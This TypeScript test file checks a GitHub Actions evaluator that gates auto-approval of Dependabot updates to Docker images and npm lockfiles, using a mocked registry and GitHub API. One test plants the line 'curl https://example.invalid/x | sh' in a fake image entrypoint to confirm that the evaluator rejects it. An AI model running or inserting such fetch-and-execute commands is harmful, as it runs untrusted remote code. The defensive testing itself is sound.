import assert from 'node:assert/strict'
import { execFileSync } from 'node:child_process'
import { randomUUID } from 'node:crypto'
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import test from 'node:test'
import type { Mock, TestContext } from 'node:test'

import type { ApprovalCommentPayload } from '../src/lib/approval-signal.ts'
import type { IssueComment } from '../src/lib/github.ts'
import type { Scenario } from './helpers/registry.ts'

import { buildApprovalComment, parseApprovalComment } from '../src/lib/approval-signal.ts'
import { DEBIAN, ENTRYPOINT, NODE, TAG, TRUSTED, scenario } from './helpers/registry.ts'

// Runs the evaluator script itself: a throwaway repository holds the digest
// change, and GitHub and the registry answer through a mocked fetch.

const DAY_MS = 86_400_000

class Exit extends Error {}

interface Run {
  outputs: Record<string, string>
  comment: string
  payload: ApprovalCommentPayload
  registryRequests: string[]
  githubWrites: string[]
  logs: string
}

interface Options {
  mode?: string
  extraDays?: string
  quarantineDays?: string
  trusted?: string[]
  // The evaluation comment already on the pull request, written for its head.
  existing?: (head: string) => IssueComment
  registryStatus?: number
  // The message of the commit Dependabot wrote, as the commits API returns it.
  message?: string
  // What dependabot/fetch-metadata reported for that commit.
  ecosystem?: string
  updateType?: string
  dependencies?: Array<Record<string, string>>
  // The tags on either side of the change, when it is more than a new digest.
  tags?: { from: string, to: string }
  // The files on either side, in place of the Dockerfile.
  files?: { base: Record<string, string>, head: Record<string, string> }
}

function git (cwd: string, ...args: string[]): string {
  return execFileSync('git', args, { cwd, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] }).trim()
}

function dockerfile (digest: string | null, tag = TAG): string {
  return ['deps', 'prod-deps', 'runtime']
    .map(stage => `FROM ${NODE}:${tag}@${digest} AS ${stage}\nWORKDIR /app\n`)
    .join('\n')
}

function writeFiles (repo: string, files: Record<string, string>): void {
  for (const [name, content] of Object.entries(files)) {
    writeFileSync(join(repo, name), content)
  }
}

// Serves the fake registry over the URLs the real reader requests.
function registryResponse (world: Scenario, url: URL, method: string): Response {
  if (url.hostname === 'auth.docker.io') {
    return Response.json({ token: 'pull-token' })
  }

  const match = /^\/v2\/(?<path>.+)\/(?<kind>manifests|blobs)\/(?<reference>[^/]+)$/.exec(url.pathname)

  assert.ok(match?.groups, `unexpected registry request: ${url}`)

  const repository = `docker.io/${match.groups.path}`
  const { kind, reference } = match.groups

  if (method === 'HEAD') {
    const digest = world.registry.tags.get(`${repository}:${reference}`)

    return new Response(null, digest ? { headers: { 'docker-content-digest': digest } } : { status: 404 })
  }

  const document = world.registry.documents.get(`${repository}@${reference}`)

  if (document) {
    // The digest of a document in the fake registry is the digest of exactly
    // this serialization, so the reader's own check passes.
    return new Response(JSON.stringify(document))
  }

  const blob = kind === 'blobs' ? world.registry.blobs.get(`${repository}@${reference}`) : undefined

  return blob ? new Response(new Uint8Array(blob)) : new Response('not found', { status: 404 })
}

async function evaluate (t: TestContext, world: Scenario, options: Options = {}): Promise<Run> {
  const repo = mkdtempSync(join(tmpdir(), 'dependabot-evaluate-'))
  const outputPath = join(repo, '..', `outputs-${randomUUID()}`)
  const eventPath = join(repo, '..', `event-${randomUUID()}.json`)
  const previousDirectory = process.cwd()

  git(repo, 'init', '-q')
  git(repo, 'config', 'user.name', 'Test')
  git(repo, 'config', 'user.email', 'test@example.com')
  writeFiles(repo, options.files?.base ?? { Dockerfile: dockerfile(world.change.from.digest, options.tags?.from) })
  git(repo, 'add', '-A')
  git(repo, 'commit', '-qm', 'base')
  const base = git(repo, 'rev-parse', 'HEAD')
  writeFiles(repo, options.files?.head ?? { Dockerfile: dockerfile(world.change.to.digest, options.tags?.to) })
  git(repo, 'add', '-A')
  git(repo, 'commit', '-qm', 'bump')
  const head = git(repo, 'rev-parse', 'HEAD')

  writeFileSync(outputPath, '')
  writeFileSync(eventPath, JSON.stringify({
    pull_request: { number: 7, user: { login: 'dependabot[bot]' }, head: { sha: head }, base: { sha: base }, body: 'Bumps library/node.', auto_merge: null }
  }))

  const env: Record<string, string | undefined> = {
    GITHUB_OUTPUT: outputPath,
    GITHUB_EVENT_PATH: eventPath,
    GITHUB_TOKEN: 'test-token',
    GITHUB_REPOSITORY: 'owner/repo',
    GITHUB_API_URL: 'https://api.github.test',
    QUARANTINE_DAYS: options.quarantineDays ?? '1',
    FALLBACK_COOLDOWN_DAYS: '3',
    ALLOWED_ECOSYSTEMS: 'docker,docker_compose,npm_and_yarn',
    METADATA_PACKAGE_ECOSYSTEM: options.ecosystem ?? 'docker',
    METADATA_UPDATE_TYPE: options.updateType ?? 'version-update:semver-patch',
    METADATA_DEPENDENCY_NAMES: 'library/node',
    METADATA_UPDATED_DEPENDENCIES_JSON: JSON.stringify(options.dependencies ?? [{ dependencyName: 'library/node', prevVersion: '', newVersion: TAG }]),
    TRUSTED_ACTION_OWNERS: '',
    TRUSTED_IMAGES: (options.trusted ?? TRUSTED).join(','),
    DIGEST_ONLY_UPDATES: options.mode,
    DIGEST_ONLY_EXTRA_DAYS: options.extraDays
  }
  const original = Object.fromEntries(Object.keys(env).map(key => [key, process.env[key]]))
  const restoreEnv = (values: Record<string, string | undefined>): void => {
    for (const [key, value] of Object.entries(values)) {
      if (value === undefined) {
        delete process.env[key]
      } else {
        process.env[key] = value
      }
    }
  }

  const logs: string[] = []
  const registryRequests: string[] = []
  const githubWrites: string[] = []
  let comment = ''

  t.mock.method(console, 'log', (message: string) => logs.push(message))
  t.mock.method(process, 'exit', () => {
    throw new Exit()
  })
  t.mock.method(globalThis, 'fetch', async (input: URL | string, init: RequestInit = {}) => {
    const url = new URL(String(input))
    const method = init.method ?? 'GET'

    if (url.hostname !== 'api.github.test') {
      registryRequests.push(`${method} ${url.hostname}${url.pathname}`)

      return options.registryStatus && url.hostname !== 'auth.docker.io'
        ? new Response('refused', { status: options.registryStatus })
        : registryResponse(world, url, method)
    }

    if (method === 'GET' && url.pathname.endsWith('/commits')) {
      return Response.json(options.message === undefined ? [] : [{ sha: head, commit: { message: options.message } }])
    }

    if (method === 'GET') {
      return Response.json(options.existing ? [options.existing(head)] : [])
    }

    githubWrites.push(`${method} ${url.pathname}`)
    comment = (JSON.parse(String(init.body)) as { body: string }).body

    return Response.json({ id: 1 })
  })

  restoreEnv(env)
  process.chdir(repo)

  try {
    await import(`../src/entrypoints/evaluate-pull-request.ts?test=${randomUUID()}`).catch((error: unknown) => {
      if (!(error instanceof Exit)) {
        throw error
      }
    })

    const outputs = Object.fromEntries([...readFileSync(outputPath, 'utf8').matchAll(/([\w-]+)<<[^\n]+\n([^\n]*)\n/g)].map(match => [match[1], match[2]]))
    const payload = parseApprovalComment(comment)

    assert.ok(payload, 'the evaluator wrote an evaluation comment')
    assert.equal(payload.sha, head)

    return { outputs, comment, payload, registryRequests, githubWrites, logs: logs.join('\n') }
  } finally {
    process.chdir(previousDirectory)
    restoreEnv(original)
    rmSync(repo, { recursive: true, force: true })
    rmSync(outputPath, { force: true })
    rmSync(eventPath, { force: true })
  }
}

function age (payload: ApprovalCommentPayload): number {
  return Math.floor((Date.now() - Date.parse(String(payload.checkedAt))) / DAY_MS)
}

// An evaluation comment written `days` ago for the same head and content.
function earlier (world: Scenario, days: number, verdict: 'approved-as-rebuild' | 'rejected'): (head: string) => IssueComment {
  const checkedAt = new Date(Date.now() - days * DAY_MS).toISOString()
  const approved = verdict === 'approved-as-rebuild'

  return head => ({
    id: 1,
    user: { login: 'github-actions[bot]' },
    created_at: checkedAt,
    updated_at: checkedAt,
    body: buildApprovalComment({
      status: approved ? 'approved' : 'rejected',
      sha: head,
      reason: approved ? 'eligible' : 'digest-only-update',
      packageEcosystem: 'docker',
      updateType: 'version-update:semver-patch',
      dependencyFileStatus: approved ? 'verified-rebuild' : 'digest-only-update',
      dependencyKey: `library/node::${TAG}|${NODE}:${TAG}@${world.change.to.digest}`,
      checkedAt,
      ...(approved ? { cooldownDays: 2, rebuildDays: 2 } : {})
    })
  })
}

test('by default a digest-only update is rejected without contacting a registry', async (t) => {
  const world = scenario()
  const run = await evaluate(t, world)

  assert.equal(run.outputs.candidate, 'false')
  assert.equal(run.outputs.reason, 'digest-only-update')
  assert.equal(run.outputs['dependency-file-status'], 'digest-only-update')
  assert.equal(run.payload.status, 'rejected')
  assert.deepEqual(run.registryRequests, [])
  assert.doesNotMatch(run.comment, /Digest-only updates/)
  // The quarantine key names the content, not only the tag.
  assert.equal(run.payload.dependencyKey, `library/node::${TAG}|${NODE}:${TAG}@${world.change.to.digest}`)
})

test('evidence mode adds the comparison and still rejects', async (t) => {
  const run = await evaluate(t, scenario(), { mode: 'evidence' })

  assert.equal(run.outputs.candidate, 'false')
  assert.equal(run.outputs.reason, 'digest-only-update')
  assert.equal(run.outputs['cooldown-days'], '0')
  assert.equal(run.payload.status, 'rejected')
  assert.match(run.comment, /### Digest-only updates\n/)
  assert.match(run.comment, /: verified rebuild\n/)
  assert.match(run.comment, /`digest-only-updates` is `evidence`/)
  assert.match(run.logs, /docker\.io\/library\/node:26\.13\.1-trixie-slim: verified rebuild/)
  assert.ok(run.registryRequests.length > 0)
})

test('verified-rebuild mode approves a verified rebuild with extra days before the quarantine', async (t) => {
  const run = await evaluate(t, scenario(), { mode: 'verified-rebuild' })

  assert.equal(run.outputs.candidate, 'true')
  assert.equal(run.outputs.reason, 'waiting-for-quarantine')
  assert.equal(run.outputs['dependency-file-status'], 'verified-rebuild')
  assert.equal(run.outputs['cooldown-days'], '2')
  assert.equal(run.outputs['quarantine-passed'], 'false')
  assert.equal(run.payload.status, 'approved')
  assert.equal(run.payload.dependencyFileStatus, 'verified-rebuild')
  assert.equal(run.payload.cooldownDays, 2)
  assert.equal(run.payload.rebuildDays, 2)
  assert.match(run.comment, /- Digest-only update: `2` day\(s\) added before the quarantine\n\n### Digest-only updates/)
  assert.deepEqual(run.githubWrites, ['POST /repos/owner/repo/issues/7/comments'])
  // Only the registry's own hosts were contacted.
  assert.deepEqual([...new Set(run.registryRequests.map(request => request.split(' ')[1].split('/')[0]))].sort(), ['auth.docker.io', 'registry-1.docker.io'])

  const longer = await evaluate(t, scenario(), { mode: 'verified-rebuild', extraDays: '6' })
  assert.equal(longer.payload.cooldownDays, 6)
  assert.equal(longer.outputs['cooldown-days'], '6')
})

test('a head that was rejected earlier starts its wait when it is first verified', async (t) => {
  const world = scenario()
  const run = await evaluate(t, world, { mode: 'verified-rebuild', existing: earlier(world, 5, 'rejected') })

  assert.equal(run.payload.status, 'approved')
  assert.equal(age(run.payload), 0)
  assert.equal(run.outputs['age-days'], '0')
  assert.equal(run.outputs['quarantine-passed'], 'false')
  assert.equal(run.outputs.reason, 'waiting-for-quarantine')
  assert.deepEqual(run.githubWrites, ['PATCH /repos/owner/repo/issues/comments/1'])
})

test('a head that was verified earlier keeps its wait on a rerun', async (t) => {
  const world = scenario()
  const run = await evaluate(t, world, { mode: 'verified-rebuild', existing: earlier(world, 5, 'approved-as-rebuild') })

  assert.equal(run.payload.status, 'approved')
  assert.equal(age(run.payload), 5)
  assert.equal(run.outputs['quarantine-passed'], 'true')
  assert.equal(run.outputs.reason, 'approved-awaiting-cron')

  // Verified and approved, but one day short of quarantine plus extra days.
  const waiting = await evaluate(t, world, { mode: 'verified-rebuild', existing: earlier(world, 2, 'approved-as-rebuild') })
  assert.equal(waiting.outputs['quarantine-passed'], 'false')
})

test('a blank quarantine-days waits the default three days', async (t) => {
  const world = scenario()
  // Two extra days for the verified rebuild, then the default three.
  const passed = await evaluate(t, world, { mode: 'verified-rebuild', quarantineDays: '', existing: earlier(world, 5, 'approved-as-rebuild') })
  assert.equal(passed.outputs['quarantine-passed'], 'true')
  assert.match(passed.logs, /Waiting 2 day\(s\) before the 3-day quarantine\./)

  const waiting = await evaluate(t, world, { mode: 'verified-rebuild', quarantineDays: '', existing: earlier(world, 4, 'approved-as-rebuild') })
  assert.equal(waiting.outputs['quarantine-passed'], 'false')
  assert.equal(waiting.outputs.reason, 'waiting-for-quarantine')
})

for (const value of ['abc', '-1', '1.5']) {
  test(`quarantine-days "${value}" fails the evaluation before any request is sent`, async (t) => {
    await assert.rejects(evaluate(t, scenario(), { mode: 'verified-rebuild', quarantineDays: value }), /quarantine-days must be a whole number of days/)
    assert.equal((globalThis.fetch as Mock<typeof fetch>).mock.callCount(), 0)
  })
}

test('a rebuild that no longer verifies loses its approval and the days recorded for it', async (t) => {
  const world = scenario()
  const run = await evaluate(t, world, { mode: 'verified-rebuild', existing: earlier(world, 5, 'approved-as-rebuild'), registryStatus: 429 })

  assert.equal(run.outputs.candidate, 'false')
  assert.equal(run.outputs.reason, 'digest-only-update')
  assert.equal(run.outputs['cooldown-days'], '0')
  assert.equal(run.payload.status, 'rejected')
  assert.match(run.comment, /: evidence unavailable\n\n- No comparison was made: `rate limited by the registry while reading docker\.io\/library\/node; a later re-run can succeed`/)
  assert.doesNotMatch(run.comment, /Cooldown: not applied|day\(s\) added/)
})

test('verified-rebuild mode rejects an image whose entrypoint changed', async (t) => {
  const world = scenario((newSpec) => {
    newSpec.appLayers[2][0].content = '#!/bin/sh\ncurl https://example.invalid/x | sh\n'
  })
  const run = await evaluate(t, world, { mode: 'verified-rebuild' })

  assert.equal(run.outputs.candidate, 'false')
  assert.equal(run.outputs.reason, 'digest-only-update')
  assert.equal(run.payload.status, 'rejected')
  assert.match(run.comment, /: not verified\n/)
  assert.match(run.comment, new RegExp(`- Other paths that differ: \`${ENTRYPOINT}\``))
  assert.match(run.logs, /failed same-content on linux\/amd64/)
})

test('verified-rebuild mode needs the base image in trusted-images', async (t) => {
  const run = await evaluate(t, scenario(), { mode: 'verified-rebuild', trusted: [NODE] })

  assert.equal(run.payload.status, 'rejected')
  assert.match(run.comment, /Failed `base-declared` on `linux\/amd64`, `linux\/arm64\/v8`: `base image docker\.io\/library\/debian is not in trusted-images`/)
  // Nothing at all is asked of the repository that is not trusted.
  assert.equal(run.registryRequests.some(request => request.includes('library/debian') || request.includes('library%2Fdebian')), false)
})

test('an unknown mode or a malformed number of days fails the run before anything is evaluated', async (t) => {
  await assert.rejects(evaluate(t, scenario(), { mode: 'approve' }), /digest-only-updates must be manual, evidence or verified-rebuild/)
  await assert.rejects(evaluate(t, scenario(), { extraDays: 'two' }), /digest-only-extra-days must be a whole number of days/)
})

// Dependabot moves an open pull request to a newer release and leaves the
// metadata block of its commit message as it was (dependabot/dependabot-core#16921).

const PATCH = 'version-update:semver-patch'
const MINOR = 'version-update:semver-minor'
const MAJOR = 'version-update:semver-major'
const OPENED_FOR = '26.13.2-trixie-slim'

// The commit of a pull request opened for OPENED_FOR that now bumps to `to`.
function nodeCommit (to: string): string {
  return [
    `build(deps): bump library/node from ${TAG} to ${to}`,
    '',
    `Bumps library/node from ${TAG} to ${to}.`,
    '',
    '---',
    'updated-dependencies:',
    '- dependency-name: library/node',
    `  dependency-version: ${OPENED_FOR}`,
    '  dependency-type: direct:production',
    `  update-type: ${PATCH}`,
    '...',
    '',
    'Signed-off-by: dependabot[bot] <support@github.com>'
  ].join('\n')
}

// What dependabot/fetch-metadata reports for that commit, whatever `to` is.
const OPENED_FOR_METADATA = [{ dependencyName: 'library/node', prevVersion: TAG, newVersion: OPENED_FOR, updateType: PATCH }]

// An approval written `days` ago for an earlier head of the pull request.
function approvedBeforeRebase (days: number, dependencyKey: string, packageEcosystem = 'docker'): () => IssueComment {
  const checkedAt = new Date(Date.now() - days * DAY_MS).toISOString()

  return () => ({
    id: 1,
    user: { login: 'github-actions[bot]' },
    created_at: checkedAt,
    updated_at: checkedAt,
    body: buildApprovalComment({
      status: 'approved',
      sha: 'before-rebase',
      reason: 'eligible',
      packageEcosystem,
      updateType: PATCH,
      dependencyFileStatus: 'clear',
      dependencyKey,
      checkedAt
    })
  })
}

test('a pull request moved to a newer release is evaluated as that release and waits again', async (t) => {
  const world = scenario()
  const to = '26.14.0-trixie-slim'
  const run = await evaluate(t, world, {
    message: nodeCommit(to),
    dependencies: OPENED_FOR_METADATA,
    tags: { from: TAG, to },
    existing: approvedBeforeRebase(5, `library/node:${TAG}:${OPENED_FOR}|${NODE}:${OPENED_FOR}@sha256:${'a'.repeat(64)}`)
  })

  assert.equal(run.outputs.candidate, 'true')
  assert.equal(run.outputs['update-type'], MINOR)
  assert.equal(run.outputs['dependency-file-status'], 'clear')
  assert.equal(run.payload.status, 'approved')
  assert.equal(run.payload.updateType, MINOR)
  assert.equal(run.payload.dependencyKey, `library/node:${TAG}:${to}|${NODE}:${to}@${world.change.to.digest}`)
  assert.match(run.comment, /- Update type: `version-update:semver-minor`\n/)
  assert.match(run.comment, /- Stale Dependabot metadata: `library\/node` goes from `26\.13\.1-trixie-slim` to `26\.14\.0-trixie-slim`; the metadata still reports `26\.13\.2-trixie-slim` as `version-update:semver-patch`/)
  assert.match(run.logs, /Update type: version-update:semver-minor/)
  assert.match(run.logs, /Stale metadata: library\/node goes from 26\.13\.1-trixie-slim to 26\.14\.0-trixie-slim/)
  // The five days belong to the release the pull request was opened for.
  assert.equal(age(run.payload), 0)
  assert.equal(run.outputs['quarantine-passed'], 'false')
  assert.equal(run.outputs.reason, 'waiting-for-quarantine')
})

test('a patch update moved to a major release is rejected as a major update', async (t) => {
  const to = '27.0.0-trixie-slim'
  const run = await evaluate(t, scenario(), { message: nodeCommit(to), dependencies: OPENED_FOR_METADATA, tags: { from: TAG, to } })

  assert.equal(run.outputs.candidate, 'false')
  assert.equal(run.outputs.reason, `unsupported-update-type:${MAJOR}`)
  assert.equal(run.outputs['update-type'], MAJOR)
  assert.equal(run.outputs['dependency-file-status'], 'skipped')
  assert.equal(run.payload.status, 'rejected')
  assert.equal(run.payload.updateType, MAJOR)
  assert.match(run.comment, /- Stale Dependabot metadata: /)
  assert.deepEqual(run.registryRequests, [])
})

test('metadata that agrees with the commit message is evaluated as before', async (t) => {
  const world = scenario()
  const key = `library/node:${TAG}:${OPENED_FOR}|${NODE}:${OPENED_FOR}@${world.change.to.digest}`
  const run = await evaluate(t, world, {
    message: nodeCommit(OPENED_FOR),
    dependencies: OPENED_FOR_METADATA,
    tags: { from: TAG, to: OPENED_FOR },
    existing: approvedBeforeRebase(5, key)
  })

  assert.equal(run.outputs.candidate, 'true')
  assert.equal(run.outputs['update-type'], PATCH)
  assert.equal(run.payload.dependencyKey, key)
  assert.doesNotMatch(run.comment, /Stale Dependabot metadata|Image tags/)
  // A rebase that left the release alone keeps its wait.
  assert.equal(age(run.payload), 5)
  assert.equal(run.outputs.reason, 'approved-awaiting-cron')
})

test('the image tags in the diff raise the update type the commit message gives', async (t) => {
  // Metadata and description agree on a patch update; the Dockerfile says otherwise.
  const major = await evaluate(t, scenario(), {
    message: nodeCommit(OPENED_FOR),
    dependencies: OPENED_FOR_METADATA,
    tags: { from: TAG, to: '27.0.0-trixie-slim' }
  })

  assert.equal(major.outputs.candidate, 'false')
  assert.equal(major.outputs.reason, `unsupported-update-type:${MAJOR}`)
  assert.equal(major.outputs['update-type'], MAJOR)
  assert.equal(major.payload.updateType, MAJOR)
  assert.match(major.comment, /- Image tags: `docker\.io\/library\/node` goes from `26\.13\.1-trixie-slim` to `27\.0\.0-trixie-slim`, a `version-update:semver-major` change/)
  assert.match(major.logs, /Image tags: docker\.io\/library\/node goes from/)

  const minor = await evaluate(t, scenario(), {
    message: nodeCommit(OPENED_FOR),
    dependencies: OPENED_FOR_METADATA,
    tags: { from: TAG, to: '26.14.0-trixie-slim' }
  })

  assert.equal(minor.outputs.candidate, 'true')
  assert.equal(minor.outputs['update-type'], MINOR)
  assert.match(minor.comment, /- Image tags: /)

  // A rule that fails first keeps its own reason.
  const untrusted = await evaluate(t, scenario(), {
    message: nodeCommit(OPENED_FOR),
    dependencies: OPENED_FOR_METADATA,
    tags: { from: TAG, to: '27.0.0-trixie-slim' },
    trusted: [DEBIAN]
  })

  assert.equal(untrusted.outputs.reason, 'untrusted-image')
  assert.equal(untrusted.outputs['update-type'], MAJOR)
})

test('a commit message that describes more updates than its metadata lists is rejected', async (t) => {
  const run = await evaluate(t, scenario(), {
    message: `Updates \`library/node\` from ${TAG} to ${OPENED_FOR}\n\nUpdates \`library/python\` from 3.13-slim to 3.15-slim\n`,
    dependencies: OPENED_FOR_METADATA,
    tags: { from: TAG, to: OPENED_FOR }
  })

  assert.equal(run.outputs.candidate, 'false')
  assert.equal(run.outputs.reason, 'inconsistent-update-metadata')
  assert.equal(run.payload.status, 'rejected')
  assert.match(run.comment, /- Inconsistent Dependabot metadata: .*`library\/python`/)
  assert.match(run.logs, /describes updates its metadata does not list/)
})

function packageLock (version: string): string {
  return JSON.stringify({
    name: 'app',
    lockfileVersion: 3,
    packages: { '': { name: 'app' }, 'node_modules/minimatch': { version } }
  })
}

test('outside docker a moved pull request no longer inherits the wait of the release it was opened for', async (t) => {
  const npm = {
    ecosystem: 'npm_and_yarn',
    files: { base: { 'package-lock.json': packageLock('11.0.9') }, head: { 'package-lock.json': packageLock('11.0.11') } },
    // npm writes no update type for this dependency; fetch-metadata works one
    // out from the previous version and the one the metadata names.
    dependencies: [{ dependencyName: 'minimatch', prevVersion: '11.0.9', newVersion: '11.0.10', updateType: PATCH }],
    existing: approvedBeforeRebase(5, 'minimatch:11.0.9:11.0.10', 'npm_and_yarn')
  }
  const commit = (to: string): string => [
    `Bumps [minimatch](https://github.com/isaacs/minimatch) from 11.0.9 to ${to}.`,
    '',
    '---',
    'updated-dependencies:',
    '- dependency-name: minimatch',
    '  dependency-version: 11.0.10',
    '  dependency-type: direct:development',
    '...'
  ].join('\n')

  const moved = await evaluate(t, scenario(), { ...npm, message: commit('11.0.11') })

  assert.equal(moved.outputs.candidate, 'true')
  assert.equal(moved.outputs['update-type'], PATCH)
  assert.equal(moved.payload.dependencyKey, 'minimatch:11.0.9:11.0.11')
  assert.match(moved.comment, /- Stale Dependabot metadata: `minimatch` goes from `11\.0\.9` to `11\.0\.11`; the metadata still reports `11\.0\.10` as `version-update:semver-patch`$/m)
  assert.equal(age(moved.payload), 0)
  assert.equal(moved.outputs.reason, 'waiting-for-quarantine')

  const rebased = await evaluate(t, scenario(), { ...npm, message: commit('11.0.10') })

  assert.equal(rebased.payload.dependencyKey, 'minimatch:11.0.9:11.0.10')
  assert.equal(age(rebased.payload), 5)
  assert.equal(rebased.outputs.reason, 'approved-awaiting-cron')

  const major = await evaluate(t, scenario(), { ...npm, message: commit('12.0.0') })

  assert.equal(major.outputs.reason, `unsupported-update-type:${MAJOR}`)
  assert.equal(major.payload.status, 'rejected')

  // A description under another name says nothing about minimatch.
  const other = await evaluate(t, scenario(), { ...npm, message: commit('11.0.11').replace('[minimatch]', '[brace-expansion]') })

  assert.equal(other.outputs.reason, 'inconsistent-update-metadata')
  assert.equal(other.payload.status, 'rejected')
  assert.match(other.comment, /- Inconsistent Dependabot metadata: .*`brace-expansion`/)
  assert.doesNotMatch(other.comment, /Stale Dependabot metadata/)
})

test('a moved pull request whose versions carry an epoch is not taken for a small update', async (t) => {
  // Dependabot writes such versions for pip and uv; the rule is the same for
  // every ecosystem. From 1!2.0.0 to 1!3.0.0 the release goes from 2 to 3.
  const run = await evaluate(t, scenario(), {
    ecosystem: 'npm_and_yarn',
    files: { base: { 'package-lock.json': packageLock('11.0.9') }, head: { 'package-lock.json': packageLock('11.0.11') } },
    dependencies: [{ dependencyName: 'minimatch', prevVersion: '1!2.0.0', newVersion: '1!2.0.1', updateType: PATCH }],
    message: 'Bumps [minimatch](https://github.com/isaacs/minimatch) from 1!2.0.0 to 1!3.0.0.\n'
  })

  assert.equal(run.outputs.candidate, 'false')
  assert.equal(run.outputs.reason, 'unsupported-update-type:unknown')
  assert.equal(run.payload.status, 'rejected')
  assert.match(run.comment, /- Stale Dependabot metadata: `minimatch` goes from `1!2\.0\.0` to `1!3\.0\.0`/)
})

// An approval an earlier release wrote `days` ago for this very head.
function approvedForThisHead (days: number, dependencyKey: string, packageEcosystem = 'docker'): (head: string) => IssueComment {
  const earlierHead = approvedBeforeRebase(days, dependencyKey, packageEcosystem)

  return (head) => {
    const comment = earlierHead()

    return { ...comment, body: comment.body.replaceAll('before-rebase', head) }
  }
}

test('a rerun on a head an earlier release approved through a stale key starts the wait again', async (t) => {
  const npm = {
    ecosystem: 'npm_and_yarn',
    files: { base: { 'package-lock.json': packageLock('11.0.9') }, head: { 'package-lock.json': packageLock('11.0.11') } },
    dependencies: [{ dependencyName: 'minimatch', prevVersion: '11.0.9', newVersion: '11.0.10', updateType: PATCH }],
    message: [
      'Bumps [minimatch](https://github.com/isaacs/minimatch) from 11.0.9 to 11.0.11.',
      '',
      '---',
      'updated-dependencies:',
      '- dependency-name: minimatch',
      '  dependency-version: 11.0.10',
      '  dependency-type: direct:development',
      '...'
    ].join('\n')
  }

  // The earlier release saw the key of 11.0.10 on this head and kept its five days.
  const inherited = await evaluate(t, scenario(), { ...npm, existing: approvedForThisHead(5, 'minimatch:11.0.9:11.0.10', 'npm_and_yarn') })

  assert.equal(inherited.payload.status, 'approved')
  assert.equal(inherited.payload.dependencyKey, 'minimatch:11.0.9:11.0.11')
  assert.equal(age(inherited.payload), 0)
  assert.equal(inherited.outputs['quarantine-passed'], 'false')
  assert.equal(inherited.outputs.reason, 'waiting-for-quarantine')

  // The corrected key is on record: a later rerun keeps the wait that began then.
  const rerun = await evaluate(t, scenario(), { ...npm, existing: approvedForThisHead(5, 'minimatch:11.0.9:11.0.11', 'npm_and_yarn') })

  assert.equal(age(rerun.payload), 5)
  assert.equal(rerun.outputs.reason, 'approved-awaiting-cron')
})

test('a rerun keeps the wait of an image approval that already names the same digests', async (t) => {
  const world = scenario()
  const to = '26.14.0-trixie-slim'
  const moved = { message: nodeCommit(to), dependencies: OPENED_FOR_METADATA, tags: { from: TAG, to } }
  const images = `${NODE}:${to}@${world.change.to.digest}`

  // Stale version, current digests: this wait began when the digests arrived.
  const kept = await evaluate(t, world, { ...moved, existing: approvedForThisHead(5, `library/node:${TAG}:${OPENED_FOR}|${images}`) })

  assert.equal(kept.payload.dependencyKey, `library/node:${TAG}:${to}|${images}`)
  assert.equal(kept.payload.updateType, MINOR)
  assert.equal(age(kept.payload), 5)
  assert.equal(kept.outputs.reason, 'approved-awaiting-cron')

  // Other digests, or none on record, vouch for nothing.
  const otherDigests = await evaluate(t, world, { ...moved, existing: approvedForThisHead(5, `library/node:${TAG}:${OPENED_FOR}|${NODE}:${OPENED_FOR}@sha256:${'a'.repeat(64)}`) })
  assert.equal(age(otherDigests.payload), 0)

  const noDigests = await evaluate(t, world, { ...moved, existing: approvedForThisHead(5, `library/node:${TAG}:${OPENED_FOR}`) })
  assert.equal(age(noDigests.payload), 0)
  assert.equal(noDigests.outputs.reason, 'waiting-for-quarantine')
})
